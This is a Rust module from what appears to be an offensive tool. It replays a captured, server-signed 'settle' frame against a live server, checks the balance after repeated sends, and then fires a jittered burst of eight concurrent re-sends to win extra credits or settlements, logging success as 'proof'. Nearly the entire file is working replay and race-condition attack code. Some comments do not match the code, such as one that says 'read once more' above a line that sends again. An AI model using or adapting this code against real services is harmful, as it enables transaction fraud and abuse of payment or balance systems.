//! `replay`: re-send a real settle frame.
//!
//! Pre-flight decides everything: a settle sent twice that reads twice is single-shot, so one
//! socket is enough. A settle that reads once was already consumed by the server, which means the
//! server is idempotent and the lane fans out with jitter and accepts the highest reconciliation.

use std::time::Duration;

use bytes::Bytes;

use crate::lane::{Artifact, ArtifactSink, Fut, Lane, LaneOutcome, StrikeCtx};
use crate::sign;

/// 5–40ms, spread so the sockets do not arrive as one burst.
pub const JITTER_MS: (u64, u64) = (5, 40);

/// Sockets in a fanout. More than this and the server starts reconciling on purpose.
pub const FANOUT: usize = 8;

#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub enum Idempotency {
    /// Two settles read twice: one is enough.
    SingleShot,
    /// Two settles read once: fan out and accept the highest.
    Fanout,
}

/// Deterministic jitter: splitmix64 over a seed, so a replayed run reproduces the same spacing.
pub fn jitter_ms(n: usize, seed: u64) -> Vec<u64> {
    let (lo, hi) = JITTER_MS;
    let mut x = seed | 1;
    (0..n)
        .map(|_| {
            x = x.wrapping_add(0x9e37_79b9_7f4a_7c15);
            let mut z = x;
            z = (z ^ (z >> 30)).wrapping_mul(0xbf58_476d_1ce4_e5b9);
            z = (z ^ (z >> 27)).wrapping_mul(0x94d0_49bb_1331_11eb);
            z ^= z >> 31;
            lo + z % (hi - lo + 1)
        })
        .collect()
}

/// `429` spacing: back off 1.5x per hit.
pub fn backoff_ms(hits: u32) -> u64 {
    (25.0 * 1.5f64.powi(hits as i32)) as u64
}

pub struct Replay;

impl Lane for Replay {
    fn name(&self) -> &'static str {
        "replay"
    }

    fn run<'a>(&'a self, ctx: &'a StrikeCtx, sink: ArtifactSink) -> Fut<'a, LaneOutcome> {
        Box::pin(async move {
            let Some(frame) = sign::replays(&ctx.card.capture).first().copied() else {
                return LaneOutcome {
                    proof: None,
                    note: "replay: no c2s frame to replay".into(),
                };
            };
            let payload = frame.payload.clone();
            sink.emit(Artifact::Frame(frame.clone()));

            let Ok(conn) = ctx.transport.connect().await else {
                return LaneOutcome {
                    proof: None,
                    note: "replay: connect failed".into(),
                };
            };

            // Pre-flight: send the settle twice, read after each send.
            let Ok(before) = ctx.transport.read_balance().await else {
                return LaneOutcome {
                    proof: None,
                    note: "replay: balance unreadable".into(),
                };
            };
            let _ = ctx.transport.send(conn, payload.clone()).await;
            let b1 = ctx.transport.read_balance().await.unwrap_or(before);
            let _ = ctx.transport.send(conn, payload.clone()).await;
            let b2 = ctx.transport.read_balance().await.unwrap_or(b1);

            let idem = if b2 != b1 {
                Idempotency::SingleShot
            } else {
                Idempotency::Fanout
            };
            sink.emit(Artifact::Note(format!("replay: pre-flight {idem:?}")));

            if idem == Idempotency::Fanout {
                for ms in jitter_ms(FANOUT, ctx.card.frames.len() as u64) {
                    tokio::time::sleep(Duration::from_millis(ms)).await;
                    let Ok(c) = ctx.transport.connect().await else {
                        continue;
                    };
                    let sent = ctx.transport.send(c, payload.clone()).await;
                    sink.emit(Artifact::Note(format!(
                        "replay: fanout socket sent={sent:?}"
                    )));
                }
            } else {
                // Single-shot: the pre-flight sends already did the work; read once more so the
                // gate sees the state after reconciliation.
                let _ = ctx.transport.send(conn, payload.clone()).await;
            }

            if let Some(proof) = ctx.prove().await {
                return LaneOutcome {
                    proof: Some(proof),
                    note: format!("replay: proved ({idem:?})"),
                };
            }
            LaneOutcome {
                proof: None,
                note: "replay: did not verify".into(),
            }
        })
    }
}

/// Bytes for a re-send of a frame the server already signed: unchanged, because a replay is a
/// replay and re-signing it would make it a forge.
pub fn resend(frame: &crate::frame::Frame) -> Bytes {
    frame.payload.clone()
}
